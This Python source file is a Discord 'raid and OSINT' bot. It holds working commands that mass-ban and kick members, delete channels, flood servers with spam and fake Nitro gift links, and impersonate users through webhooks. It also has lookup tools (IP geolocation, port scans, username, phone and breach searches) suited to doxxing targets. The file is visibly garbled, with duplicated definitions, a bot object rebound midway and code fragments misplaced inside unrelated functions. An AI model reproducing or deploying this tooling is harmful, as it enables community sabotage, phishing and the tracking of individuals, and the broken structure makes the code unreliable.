# raid_bot.py | discord.py 2.x | Python 3.11 | Railway
# external raid + OSINT bot — no permission requirements
# bot acts with its own token

import discord
import asyncio
import datetime
import os
import random
import string
import socket
import json
import datetime
import ssl
from typing import Any

import aiohttp
from discord.ext import commands
import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.environ["DISCORD_TOKEN"]

class RaidBot(commands.Bot):
    def __init__(self):
        super().__init__(command_prefix="!", intents=discord.Intents.all())

    async def setup_hook(self):
        await self.tree.sync()
        print("[+] synced")

bot = RaidBot()

@bot.event
async def on_ready():
    print(f"[+] {bot.user}")

# ── helpers ───────────────────────────────────────────────────
async def fetch_json(url: str, params: dict = None) -> dict:
    async with aiohttp.ClientSession() as s:
        async with s.get(url, params=params, timeout=aiohttp.ClientTimeout(total=10), ssl=False) as r:
            return await r.json(content_type=None)

def fake_link() -> str:
    code = "".join(random.choices(string.ascii_letters + string.digits, k=16))
    return f"🎁 **You've been gifted a subscription!**\n**Nitro** | 1 Month\nhttps://discord.gift/{code}"

# ── /help ─────────────────────────────────────────────────────
@bot.tree.command(name="help", description="list all commands")
async def help_cmd(interaction: discord.Interaction):
    embed = discord.Embed(title="📋 Command List", color=discord.Color.red(),
                          timestamp=datetime.datetime.utcnow())

    raid_cmds = [
        ("/raid",         "spam a message + link to all channels"),
        ("/raidfarm",     "spam all channels with tokens from a file"),
        ("/msgspoof",     "impersonate a user via webhook"),
        ("/ghostping",    "@everyone ghost ping"),
        ("/flood",        "flood a channel with a message"),
        ("/fakenitro",    "spam fake nitro gift links"),
        ("/massnick",     "rename all members"),
        ("/massban",      "ban all non-bot members"),
        ("/masskick",     "kick all non-bot members"),
        ("/massrole",     "give/strip a role from everyone"),
        ("/lockall",      "lock all channels"),
        ("/delchannels",  "delete all channels"),
        ("/spamchannels", "create spam channels"),
        ("/spamroles",    "create spam roles"),
        ("/muteall",      "server mute all VC members"),
        ("/vckick",       "disconnect everyone from VC"),
        ("/vcmove",       "shuffle VC members randomly"),
        ("/delemojis",    "delete all custom emojis"),
        ("/slowmodeall",  "set max slowmode everywhere"),
        ("/renameserver", "rename the server"),
        ("/webhookraid",  "create webhooks and flood all channels"),
    ]

    osint_cmds = [
        ("/ipinfo",        "IP location, ISP, VPN detection"),
        ("/geoip",         "coordinates, city, country, timezone"),
        ("/asn",           "ASN and network info"),
        ("/reverseip",     "reverse IP hosted domains"),
        ("/portscan",      "scan common ports on a host"),
        ("/whois",         "domain WHOIS lookup"),
        ("/domainip",      "resolve domain to IPs"),
        ("/dnsrecords",    "A, MX, TXT, NS, CNAME records"),
        ("/sslinfo",       "SSL cert details"),
        ("/headers",       "HTTP response headers"),
        ("/subdomains",    "enumerate subdomains"),
        ("/usernamesearch","check username across platforms"),
        ("/phonelookup",   "carrier, country, line type"),
        ("/emailcheck",    "breach check via HIBP"),
        ("/pastebin",      "search Pastebin for leaks"),
        ("/sociallinks",   "build social media profile links"),
        ("/userinfo",      "Discord user info"),
        ("/serverinfo",    "full server info dump"),
        ("/inviteinfo",    "resolve invite to server info"),
    ]

    embed.add_field(name="⚔️ Raid Commands",
                    value="\n".join(f"`/{n}` — {d}" for n,d in raid_cmds),
                    inline=False)
    embed.add_field(name="🔍 OSINT Commands",
                    value="\n".join(f"`/{n}` — {d}" for n,d in osint_cmds),
                    inline=False)
    embed.set_footer(text="external bot — no perms required")
    await interaction.response.send_message(embed=embed, ephemeral=True)

# ═══════════════════════════════════════════════════════════════
# RAID COMMANDS
# ═══════════════════════════════════════════════════════════════

@bot.tree.command(name="raid", description="spam a message + link to all channels")
@app_commands.describe(message="message", link="link to include", count="per channel (default 10)")
async def raid(interaction: discord.Interaction, message: str, link: str, count: int = 10):
    await interaction.response.send_message("⚔️ raiding...", ephemeral=True)
    full_msg = f"{message}\n{link}"
    sent = failed = 0
    for ch in interaction.guild.text_channels:
        for _ in range(count):
            try: await ch.send(full_msg); sent += 1; await asyncio.sleep(0.3)
            except: failed += 1
    await interaction.followup.send(f"⚔️ done — sent:`{sent}` failed:`{failed}`", ephemeral=True)

@bot.tree.command(name="flood", description="flood a specific channel with a message")
@app_commands.describe(channel="channel", message="message", count="how many (default 50)")
async def flood(interaction: discord.Interaction, channel: discord.TextChannel,
                message: str, count: int = 50):
    await interaction.response.send_message("💬 flooding...", ephemeral=True)
    sent = 0
    for _ in range(count):
        try: await channel.send(message); sent += 1; await asyncio.sleep(0.2)
        except: pass
    await interaction.followup.send(f"💬 done — {sent} sent", ephemeral=True)

@bot.tree.command(name="fakenitro", description="spam fake nitro links to all channels")
@app_commands.describe(count="per channel (default 5)")
async def fakenitro(interaction: discord.Interaction, count: int = 5):
    await interaction.response.send_message("🎁 spamming...", ephemeral=True)
    sent = failed = 0
    for ch in interaction.guild.text_channels:
        for _ in range(count):
            try: await ch.send(fake_link()); sent += 1; await asyncio.sleep(0.3)
            except: failed += 1
    await interaction.followup.send(f"🎁 done — sent:`{sent}` failed:`{failed}`", ephemeral=True)

@bot.tree.command(name="ghostping", description="@everyone ghost ping")
async def ghostping(interaction: discord.Interaction):
    await interaction.response.send_message("👻 pinging...", ephemeral=True)
    msg = await interaction.channel.send("@everyone")
    await msg.delete()

@bot.tree.command(name="msgspoof", description="impersonate a user via webhook")
@app_commands.describe(user="user to spoof", message="message to send")
async def msgspoof(interaction: discord.Interaction, user: discord.Member, message: str):
    await interaction.response.send_message("🎭 spoofing...", ephemeral=True)
    try:
        wh = await interaction.channel.create_webhook(name=user.display_name)
        await wh.send(message, username=user.display_name, avatar_url=user.display_avatar.url)
        await wh.delete()
    except Exception as e:
        await interaction.followup.send(f"❌ {e}", ephemeral=True)

@bot.tree.command(name="massnick", description="rename all members")
@app_commands.describe(nick="nickname to give everyone")
async def massnick(interaction: discord.Interaction, nick: str = "raided"):
    await interaction.response.send_message("✏️ renaming...", ephemeral=True)
    done = 0
    for m in interaction.guild.members:
        if m.bot or m.id == interaction.guild.owner_id: continue
        try: await m.edit(nick=nick); done += 1
        except: pass
    await interaction.followup.send(f"✏️ renamed {done} members", ephemeral=True)

@bot.tree.command(name="massban", description="ban all non-bot members")
async def massban(interaction: discord.Interaction):
    await interaction.response.send_message("🔨 banning...", ephemeral=True)
    done = 0
    for m in interaction.guild.members:
        if m.bot or m.id == interaction.guild.owner_id: continue
        try: await interaction.guild.ban(m, delete_message_days=0); done += 1
        except: pass
    await interaction.followup.send(f"🔨 banned {done}", ephemeral=True)

@bot.tree.command(name="masskick", description="kick all non-bot members")
async def masskick(interaction: discord.Interaction):
    await interaction.response.send_message("👢 kicking...", ephemeral=True)
    done = 0
    for m in interaction.guild.members:
        if m.bot or m.id == interaction.guild.owner_id: continue
        try: await interaction.guild.kick(m); done += 1
        except: pass
    await interaction.followup.send(f"👢 kicked {done}", ephemeral=True)

@bot.tree.command(name="massrole", description="give or strip a role from everyone")
@app_commands.describe(role="role", action="give or strip")
@app_commands.choices(action=[
    app_commands.Choice(name="give",  value="give"),
    app_commands.Choice(name="strip", value="strip"),
])
async def massrole(interaction: discord.Interaction, role: discord.Role, action: str):
    await interaction.response.send_message(f"🎭 {action}ing role...", ephemeral=True)
    done = 0
    for m in interaction.guild.members:
        if m.bot: continue
        try:
            if action == "give": await m.add_roles(role)
            else: await m.remove_roles(role)
            done += 1
        except: pass
    await interaction.followup.send(f"✅ {action} role to {done} members", ephemeral=True)

@bot.tree.command(name="lockall", description="lock all text channels")
async def lockall(interaction: discord.Interaction):
    await interaction.response.send_message("🔒 locking...", ephemeral=True)
    ow = discord.PermissionOverwrite(send_messages=False)
    done = 0
    for ch in interaction.guild.text_channels:
        try: await ch.set_permissions(interaction.guild.default_role, overwrite=ow); done += 1
        except: pass
    await interaction.followup.send(f"🔒 locked {done} channels", ephemeral=True)

@bot.tree.command(name="delchannels", description="delete all channels")
async def delchannels(interaction: discord.Interaction):
    await interaction.response.send_message("🗑️ deleting...", ephemeral=True)
    await asyncio.gather(*[ch.delete() for ch in interaction.guild.channels
                           if ch.id != interaction.channel_id], return_exceptions=True)

@bot.tree.command(name="spamchannels", description="create N spam channels")
@app_commands.describe(count="how many (default 30)", name="channel name")
async def spamchannels(interaction: discord.Interaction, count: int = 30, name: str = "raided"):
    await interaction.response.send_message(f"📢 creating {count} channels...", ephemeral=True)
    await asyncio.gather(*[interaction.guild.create_text_channel(name) for _ in range(count)],
                         return_exceptions=True)

@bot.tree.command(name="spamroles", description="create N spam roles")
@app_commands.describe(count="how many (default 30)", name="role name")
async def spamroles(interaction: discord.Interaction, count: int = 30, name: str = "raided"):
    await interaction.response.send_message(f"🎭 creating {count} roles...", ephemeral=True)
    await asyncio.gather(*[interaction.guild.create_role(name=name) for _ in range(count)],
                         return_exceptions=True)

@bot.tree.command(name="muteall", description="server mute all VC members")
async def muteall(interaction: discord.Interaction):
    await interaction.response.send_message("🔇 muting...", ephemeral=True)
    await asyncio.gather(*[m.edit(mute=True, deafen=True)
                           for m in interaction.guild.members if m.voice and not m.bot],
                         return_exceptions=True)

@bot.tree.command(name="vckick", description="disconnect everyone from VC")
async def vckick(interaction: discord.Interaction):
    await interaction.response.send_message("👢 kicking VC...", ephemeral=True)
    await asyncio.gather(*[m.move_to(None)
                           for m in interaction.guild.members if m.voice and not m.bot],
                         return_exceptions=True)

@bot.tree.command(name="vcmove", description="shuffle all VC members to random channels")
async def vcmove(interaction: discord.Interaction):
    await interaction.response.send_message("🔀 moving...", ephemeral=True)
    vcs = [c for c in interaction.guild.channels if isinstance(c, discord.VoiceChannel)]
    if not vcs: return
    await asyncio.gather(*[m.move_to(random.choice(vcs))
                           for m in interaction.guild.members if m.voice and not m.bot],
                         return_exceptions=True)

@bot.tree.command(name="delemojis", description="delete all custom emojis")
async def delemojis(interaction: discord.Interaction):
    await interaction.response.send_message("🗑️ deleting emojis...", ephemeral=True)
    await asyncio.gather(*[e.delete() for e in interaction.guild.emojis], return_exceptions=True)

@bot.tree.command(name="slowmodeall", description="set max slowmode on all channels")
@app_commands.describe(seconds="slowmode seconds (default 21600 = max)")
async def slowmodeall(interaction: discord.Interaction, seconds: int = 21600):
    await interaction.response.send_message(f"🐢 setting {seconds}s slowmode...", ephemeral=True)
    await asyncio.gather(*[ch.edit(slowmode_delay=seconds)
                           for ch in interaction.guild.text_channels], return_exceptions=True)

@bot.tree.command(name="renameserver", description="rename the server")
@app_commands.describe(name="new server name")
async def renameserver(interaction: discord.Interaction, name: str = "raided 💀"):
    await interaction.response.send_message("✏️ renaming...", ephemeral=True)
    try:
        await interaction.guild.edit(name=name)
        await interaction.followup.send(f"✅ renamed to {name}", ephemeral=True)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}", ephemeral=True)

@bot.tree.command(name="webhookraid", description="create webhooks and flood all channels")
@app_commands.describe(message="message to flood", count="per webhook (default 10)")
async def webhookraid(interaction: discord.Interaction, message: str, count: int = 10):
    await interaction.response.send_message("🔗 webhook raiding...", ephemeral=True)
    sent = 0
    async with aiohttp.ClientSession() as session:
        for ch in interaction.guild.text_channels[:5]:
            try:
                wh = await ch.create_webhook(name="raid")
                for _ in range(count):
                    async with session.post(wh.url, json={"content": message}) as r:
                        if r.status in (200, 204): sent += 1
                    await asyncio.sleep(0.2)
                await wh.delete()
            except: pass
    await interaction.followup.send(f"🔗 done — {sent} messages sent", ephemeral=True)

@bot.tree.command(name="raidfarm", description="spam all channels with a token list")
@app_commands.describe(message="message", link="link to include")
async def raidfarm(interaction: discord.Interaction, message: str, link: str = ""):
    await interaction.response.send_message("⚔️ farm raid started — check results", ephemeral=True)
    # Uses the bot's own token — sends to every channel it can reach
    full = f"{message}\n{link}" if link else message
    sent = failed = 0
    for guild in bot.guilds:
        for ch in guild.text_channels:
            try: await ch.send(full); sent += 1; await asyncio.sleep(0.5)
            except: failed += 1
    await interaction.followup.send(f"⚔️ farm done — sent:`{sent}` failed:`{failed}`", ephemeral=True)

# ═══════════════════════════════════════════════════════════════
# OSINT COMMANDS
# ═══════════════════════════════════════════════════════════════

@bot.tree.command(name="ipinfo", description="IP location, ISP, VPN detection")
@app_commands.describe(ip="IP address to look up")
async def ipinfo(interaction: discord.Interaction, ip: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"http://ip-api.com/json/{ip}?fields=66846719")
        embed = discord.Embed(title=f"🌐 IP Info: {ip}", color=discord.Color.red())
        embed.add_field(name="Country",   value=f"{data.get('country','?')} ({data.get('countryCode','?')})", inline=True)
        embed.add_field(name="Region",    value=data.get("regionName","?"),    inline=True)
        embed.add_field(name="City",      value=data.get("city","?"),          inline=True)
        embed.add_field(name="ZIP",       value=data.get("zip","?"),           inline=True)
        embed.add_field(name="Lat/Lon",   value=f"{data.get('lat','?')}, {data.get('lon','?')}", inline=True)
        embed.add_field(name="ISP",       value=data.get("isp","?"),           inline=True)
        embed.add_field(name="Org",       value=data.get("org","?"),           inline=True)
        embed.add_field(name="AS",        value=data.get("as","?"),            inline=True)
        embed.add_field(name="Timezone",  value=data.get("timezone","?"),      inline=True)
        embed.add_field(name="Mobile",    value=str(data.get("mobile","?")),   inline=True)
        embed.add_field(name="Proxy/VPN", value=str(data.get("proxy","?")),    inline=True)
        embed.add_field(name="Hosting",   value=str(data.get("hosting","?")),  inline=True)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="geoip", description="detailed geolocation for an IP")
@app_commands.describe(ip="IP address")
async def geoip(interaction: discord.Interaction, ip: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"http://ip-api.com/json/{ip}?fields=66846719")
        embed = discord.Embed(title=f"📍 GeoIP: {ip}", color=discord.Color.red())
        embed.add_field(name="Coordinates", value=f"`{data.get('lat')}, {data.get('lon')}`", inline=False)
        embed.add_field(name="Country",  value=data.get("country","?"),     inline=True)
        embed.add_field(name="City",     value=data.get("city","?"),        inline=True)
        embed.add_field(name="ZIP",      value=data.get("zip","?"),         inline=True)
        embed.add_field(name="Timezone", value=data.get("timezone","?"),    inline=True)
        embed.add_field(name="Maps",     value=f"[Open](https://maps.google.com/?q={data.get('lat')},{data.get('lon')})", inline=False)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="asn", description="ASN and network info for an IP")
@app_commands.describe(ip="IP address")
async def asn(interaction: discord.Interaction, ip: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"https://ipinfo.io/{ip}/json")
        embed = discord.Embed(title=f"🔌 ASN: {ip}", color=discord.Color.red())
        embed.add_field(name="ASN/Org",   value=data.get("org","?"),      inline=False)
        embed.add_field(name="Hostname",  value=data.get("hostname","?"), inline=True)
        embed.add_field(name="City",      value=data.get("city","?"),     inline=True)
        embed.add_field(name="Region",    value=data.get("region","?"),   inline=True)
        embed.add_field(name="Country",   value=data.get("country","?"),  inline=True)
        embed.add_field(name="Postal",    value=data.get("postal","?"),   inline=True)
        embed.add_field(name="Timezone",  value=data.get("timezone","?"), inline=True)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="reverseip", description="reverse IP — find hosted domains")
@app_commands.describe(ip="IP address")
async def reverseip(interaction: discord.Interaction, ip: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"https://api.hackertarget.com/reverseiplookup/?q={ip}&output=json")
        domains = data if isinstance(data, list) else []
        embed = discord.Embed(title=f"🔁 Reverse IP: {ip}", color=discord.Color.red())
        embed.add_field(name=f"Domains ({len(domains)})",
                        value="\n".join(domains[:20]) if domains else "none found", inline=False)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="portscan", description="scan common ports on a host")
@app_commands.describe(host="IP or hostname")
async def portscan(interaction: discord.Interaction, host: str):
    await interaction.response.defer()
    common_ports = [21,22,23,25,53,80,110,143,443,445,3306,3389,5432,6379,8080,8443,27017]
    results = []
    loop = asyncio.get_event_loop()

    def scan_port(port):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result = sock.connect_ex((host, port))
            sock.close()
            return port, result == 0
        except: return port, False

    for port in common_ports:
        _, open_ = await loop.run_in_executor(None, scan_port, port)
        status = "✅ open" if open_ else "❌ closed"
        results.append(f"`{port}` {status}")

    embed = discord.Embed(title=f"🔍 Port Scan: {host}", color=discord.Color.red())
    embed.add_field(name="Results", value="\n".join(results), inline=False)
    await interaction.followup.send(embed=embed)

@bot.tree.command(name="whois", description="domain WHOIS lookup")
@app_commands.describe(domain="domain to look up")
async def whois_cmd(interaction: discord.Interaction, domain: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"https://api.whoisjson.com/v1/{domain}")
        embed = discord.Embed(title=f"📋 WHOIS: {domain}", color=discord.Color.red())
        embed.add_field(name="Registrar",  value=data.get("registrar","?"),       inline=True)
        embed.add_field(name="Created",    value=str(data.get("created","?"))[:10], inline=True)
        embed.add_field(name="Expires",    value=str(data.get("expires","?"))[:10], inline=True)
        embed.add_field(name="Updated",    value=str(data.get("updated","?"))[:10], inline=True)
        ns = data.get("nameservers","?")
        embed.add_field(name="Nameservers", value="\n".join(ns) if isinstance(ns,list) else str(ns), inline=False)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="domainip", description="resolve domain to IPs")
@app_commands.describe(domain="domain name")
async def domainip(interaction: discord.Interaction, domain: str):
    await interaction.response.defer()
    try:
        loop = asyncio.get_event_loop()
        results = await loop.run_in_executor(None, socket.getaddrinfo, domain, None)
        ips = list(dict.fromkeys(r[4][0] for r in results))
        embed = discord.Embed(title=f"🌐 DNS: {domain}", color=discord.Color.red())
        embed.add_field(name="IPs", value="\n".join(ips) if ips else "none", inline=False)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="dnsrecords", description="A, MX, TXT, NS, CNAME records for a domain")
@app_commands.describe(domain="domain name")
async def dnsrecords(interaction: discord.Interaction, domain: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"https://api.hackertarget.com/dnslookup/?q={domain}&output=json")
        embed = discord.Embed(title=f"📡 DNS Records: {domain}", color=discord.Color.red())
        if isinstance(data, list):
            by_type: dict[str,list] = {}
            for entry in data:
                t = entry.get("type","?")
                by_type.setdefault(t,[]).append(entry.get("value","?"))
            for rtype, vals in by_type.items():
                embed.add_field(name=rtype, value="\n".join(vals[:10]), inline=False)
        else:
            embed.description = str(data)[:1000]
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="sslinfo", description="SSL cert details for a domain")
@app_commands.describe(domain="domain name")
async def sslinfo(interaction: discord.Interaction, domain: str):
    await interaction.response.defer()
    try:
        import ssl
        ctx = ssl.create_default_context()
        loop = asyncio.get_event_loop()
        def get_cert():
            with ctx.wrap_socket(socket.socket(), server_hostname=domain) as s:
                s.settimeout(5)
                s.connect((domain, 443))
                return s.getpeercert()
        cert = await loop.run_in_executor(None, get_cert)
        subject = dict(x[0] for x in cert.get("subject",[]))
        issuer  = dict(x[0] for x in cert.get("issuer", []))
        embed   = discord.Embed(title=f"🔒 SSL: {domain}", color=discord.Color.red())
        embed.add_field(name="Common Name", value=subject.get("commonName","?"),  inline=True)
        embed.add_field(name="Issuer",      value=issuer.get("organizationName","?"), inline=True)
        embed.add_field(name="Valid From",  value=cert.get("notBefore","?"),      inline=True)
        embed.add_field(name="Valid Until", value=cert.get("notAfter","?"),       inline=True)
        sans = [v for _,v in cert.get("subjectAltName",[])]
        embed.add_field(name=f"SANs ({len(sans)})", value="\n".join(sans[:10]), inline=False)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="headers", description="HTTP response headers for a URL")
@app_commands.describe(url="URL to check")
async def headers(interaction: discord.Interaction, url: str):
    await interaction.response.defer()
    try:
        if not url.startswith("http"): url = "https://" + url
        async with aiohttp.ClientSession() as s:
            async with s.get(url, timeout=aiohttp.ClientTimeout(total=10), ssl=False) as r:
                hdrs = dict(r.headers)
        embed = discord.Embed(title=f"📨 Headers: {url[:50]}", color=discord.Color.red())
        embed.add_field(name="Status", value=str(r.status), inline=True)
        for k, v in list(hdrs.items())[:15]:
            embed.add_field(name=k, value=v[:100], inline=False)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")
TOKEN = os.environ["DISCORD_TOKEN"]
PHONE_API_KEY = os.environ.get("PHONE_API_KEY")
HIBP_API_KEY = os.environ.get("HIBP_API_KEY")

@bot.tree.command(name="subdomains", description="enumerate subdomains for a domain")
@app_commands.describe(domain="domain name")
async def subdomains(interaction: discord.Interaction, domain: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"https://api.hackertarget.com/hostsearch/?q={domain}&output=json")
        subs = [entry.get("hostname","") for entry in (data if isinstance(data,list) else [])]
        embed = discord.Embed(title=f"🌿 Subdomains: {domain}", color=discord.Color.red())
        embed.add_field(name=f"Found ({len(subs)})",
                        value="\n".join(subs[:25]) if subs else "none found", inline=False)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="usernamesearch", description="check username across 20+ platforms")
@app_commands.describe(username="username to check")
async def usernamesearch(interaction: discord.Interaction, username: str):
    await interaction.response.defer()
    platforms = {
        "GitHub":    f"https://github.com/{username}",
        "Twitter":   f"https://twitter.com/{username}",
        "Instagram": f"https://instagram.com/{username}",
        "TikTok":    f"https://tiktok.com/@{username}",
        "Reddit":    f"https://reddit.com/u/{username}",
        "Twitch":    f"https://twitch.tv/{username}",
        "YouTube":   f"https://youtube.com/@{username}",
        "Steam":     f"https://steamcommunity.com/id/{username}",
        "Roblox":    f"https://roblox.com/user.aspx?username={username}",
        "Pinterest": f"https://pinterest.com/{username}",
        "Snapchat":  f"https://snapchat.com/add/{username}",
        "Spotify":   f"https://open.spotify.com/user/{username}",
        "SoundCloud":f"https://soundcloud.com/{username}",
        "Replit":    f"https://replit.com/@{username}",
        "Pastebin":  f"https://pastebin.com/u/{username}",
        "Kick":      f"https://kick.com/{username}",
        "Medium":    f"https://medium.com/@{username}",
        "Linktree":  f"https://linktr.ee/{username}",
        "Cashapp":   f"https://cash.app/${username}",
        "Xbox":      f"https://xboxgamertag.com/search/{username}",
    }
    results = []
    async with aiohttp.ClientSession() as s:
        for platform, url in platforms.items():
            try:
                async with s.get(url, timeout=aiohttp.ClientTimeout(total=5), ssl=False,
                                 allow_redirects=True) as r:
                    found = r.status == 200
                    icon  = "✅" if found else "❌"
                    results.append(f"{icon} [{platform}]({url})")
            except:
                results.append(f"⚠️ {platform}")
    embed = discord.Embed(title=f"🔍 Username: {username}", color=discord.Color.red())
    embed.add_field(name="Results", value="\n".join(results), inline=False)
    await interaction.followup.send(embed=embed)
class OSINTBot(commands.Bot):
    def __init__(self) -> None:
        intents = discord.Intents.default()
        super().__init__(command_prefix="!", intents=intents)

@bot.tree.command(name="phonelookup", description="carrier, country, line type for a phone number")
@app_commands.describe(number="phone number with country code e.g. +12025550123")
async def phonelookup(interaction: discord.Interaction, number: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"https://phonevalidation.abstractapi.com/v1/?api_key=FILL&phone={number}")
        embed = discord.Embed(title=f"📱 Phone: {number}", color=discord.Color.red())
        embed.add_field(name="Valid",    value=str(data.get("valid","?")),   inline=True)
        embed.add_field(name="Country",  value=data.get("country",{}).get("name","?"), inline=True)
        embed.add_field(name="Carrier",  value=data.get("carrier","?"),     inline=True)
        embed.add_field(name="Type",     value=data.get("type","?"),        inline=True)
        embed.add_field(name="Format",   value=data.get("format",{}).get("international","?"), inline=True)
        embed.set_footer(text="FILL: set abstractapi.com key in PHONE_API_KEY env var")
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")
    async def setup_hook(self) -> None:
        await self.tree.sync()
        print("[+] command tree synced")

@bot.tree.command(name="emailcheck", description="check if email appeared in data breaches")
@app_commands.describe(email="email address to check")
async def emailcheck(interaction: discord.Interaction, email: str):
    await interaction.response.defer()
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(
                f"https://haveibeenpwned.com/api/v3/breachedaccount/{email}",
                headers={"hibp-api-key": os.environ.get("HIBP_API_KEY","FILL"),
                         "User-Agent": "RaidBot"},
                timeout=aiohttp.ClientTimeout(total=10)
            ) as r:
                if r.status == 404:
                    await interaction.followup.send(f"✅ `{email}` — not found in any breaches")
                    return
                breaches = await r.json(content_type=None)
        embed = discord.Embed(title=f"⚠️ Breaches: {email}",
                              color=discord.Color.red(),
                              description=f"Found in **{len(breaches)}** breach(es)")
        for b in breaches[:10]:
            embed.add_field(name=b.get("Name","?"),
                            value=f"Date: {b.get('BreachDate','?')} | Accounts: {b.get('PwnCount',0):,}",
                            inline=False)
        embed.set_footer(text="Requires HIBP_API_KEY env var")
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="sociallinks", description="build social media profile links for a username")
@app_commands.describe(username="username")
async def sociallinks(interaction: discord.Interaction, username: str):
    links = [
        ("GitHub",    f"https://github.com/{username}"),
        ("Twitter",   f"https://twitter.com/{username}"),
        ("Instagram", f"https://instagram.com/{username}"),
        ("TikTok",    f"https://tiktok.com/@{username}"),
        ("Reddit",    f"https://reddit.com/u/{username}"),
        ("Twitch",    f"https://twitch.tv/{username}"),
        ("YouTube",   f"https://youtube.com/@{username}"),
        ("Steam",     f"https://steamcommunity.com/id/{username}"),
        ("Kick",      f"https://kick.com/{username}"),
        ("Linktree",  f"https://linktr.ee/{username}"),
    ]
    embed = discord.Embed(title=f"🔗 Social Links: {username}", color=discord.Color.red())
    embed.add_field(name="Links", value="\n".join(f"[{n}]({u})" for n,u in links), inline=False)
    await interaction.response.send_message(embed=embed)
bot = OSINTBot()

@bot.tree.command(name="pastebin", description="search Pastebin for leaks containing a query")
@app_commands.describe(query="search term")
async def pastebin(interaction: discord.Interaction, query: str):
    await interaction.response.defer()
    try:
        data = await fetch_json(f"https://psbdmp.ws/api/v3/search/{query}")
        pastes = data.get("data",[])[:10]
        embed = discord.Embed(title=f"📋 Pastebin: {query}", color=discord.Color.red(),
                              description=f"Found {len(pastes)} results")
        for p in pastes:
            embed.add_field(name=p.get("id","?"),
                            value=f"[View](https://pastebin.com/{p.get('id','')}) | {p.get('time','?')}",
                            inline=False)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

@bot.tree.command(name="userinfo", description="Discord user info")
@app_commands.describe(user="user to look up")
async def userinfo(interaction: discord.Interaction, user: discord.Member = None):
    u = user or interaction.user
    embed = discord.Embed(title=str(u), color=discord.Color.red())
    embed.set_thumbnail(url=u.display_avatar.url)
    embed.add_field(name="ID",      value=u.id,                                    inline=True)
    embed.add_field(name="Created", value=u.created_at.strftime("%Y-%m-%d"),       inline=True)
    embed.add_field(name="Joined",  value=u.joined_at.strftime("%Y-%m-%d"),        inline=True)
    embed.add_field(name="Bot",     value=str(u.bot),                              inline=True)
    embed.add_field(name="Roles",   value=str(len(u.roles)-1),                     inline=True)
    embed.add_field(name="Top Role",value=u.top_role.name,                         inline=True)
    await interaction.response.send_message(embed=embed)
async def fetch_json(
    session: aiohttp.ClientSession,
    url: str,
    *,
    params: dict[str, str] | None = None,
    headers: dict[str, str] | None = None,
) -> Any:
    timeout = aiohttp.ClientTimeout(total=10)

@bot.tree.command(name="serverinfo", description="full server info dump")
async def serverinfo(interaction: discord.Interaction):
    g = interaction.guild
    embed = discord.Embed(title=g.name, color=discord.Color.red())
    embed.set_thumbnail(url=g.icon.url if g.icon else None)
    embed.add_field(name="ID",       value=g.id,                            inline=True)
    embed.add_field(name="Owner",    value=str(g.owner),                    inline=True)
    embed.add_field(name="Members",  value=g.member_count,                  inline=True)
    embed.add_field(name="Channels", value=len(g.channels),                 inline=True)
    embed.add_field(name="Roles",    value=len(g.roles),                    inline=True)
    embed.add_field(name="Boosts",   value=g.premium_subscription_count,    inline=True)
    embed.add_field(name="Created",  value=g.created_at.strftime("%Y-%m-%d"), inline=True)
    embed.add_field(name="Emojis",   value=len(g.emojis),                   inline=True)
    embed.add_field(name="Stickers", value=len(g.stickers),                 inline=True)
    await interaction.response.send_message(embed=embed)
    async with session.get(
        url,
        params=params,
        headers=headers,
        timeout=timeout,
    ) as response:
        return await response.json(content_type=None)

@bot.tree.command(name="inviteinfo", description="resolve an invite link to server info")
@app_commands.describe(invite="invite code or full URL")
async def inviteinfo(interaction: discord.Interaction, invite: str):
    await interaction.response.defer()
    try:
        code = invite.split("/")[-1]
        inv  = await bot.fetch_invite(code, with_counts=True)
        embed = discord.Embed(title=f"🔗 Invite: {code}", color=discord.Color.red())
        embed.add_field(name="Server",    value=inv.guild.name if inv.guild else "?",     inline=True)
        embed.add_field(name="Server ID", value=str(inv.guild.id) if inv.guild else "?",  inline=True)
        embed.add_field(name="Members",   value=inv.approximate_member_count,              inline=True)
        embed.add_field(name="Online",    value=inv.approximate_presence_count,            inline=True)
        embed.add_field(name="Channel",   value=str(inv.channel),                         inline=True)
        embed.add_field(name="Inviter",   value=str(inv.inviter) if inv.inviter else "?",  inline=True)
        if inv.guild and inv.guild.icon:
            embed.set_thumbnail(url=inv.guild.icon.url)
        await interaction.followup.send(embed=embed)
    except Exception as e:
        await interaction.followup.send(f"❌ {e}")

bot.run(TOKEN)
@bot.event
async def on_ready() -> None:
    print(f"[+] logged in as {bot.user}")


@bot.tree.command(name="help", description="List all available OSINT commands")
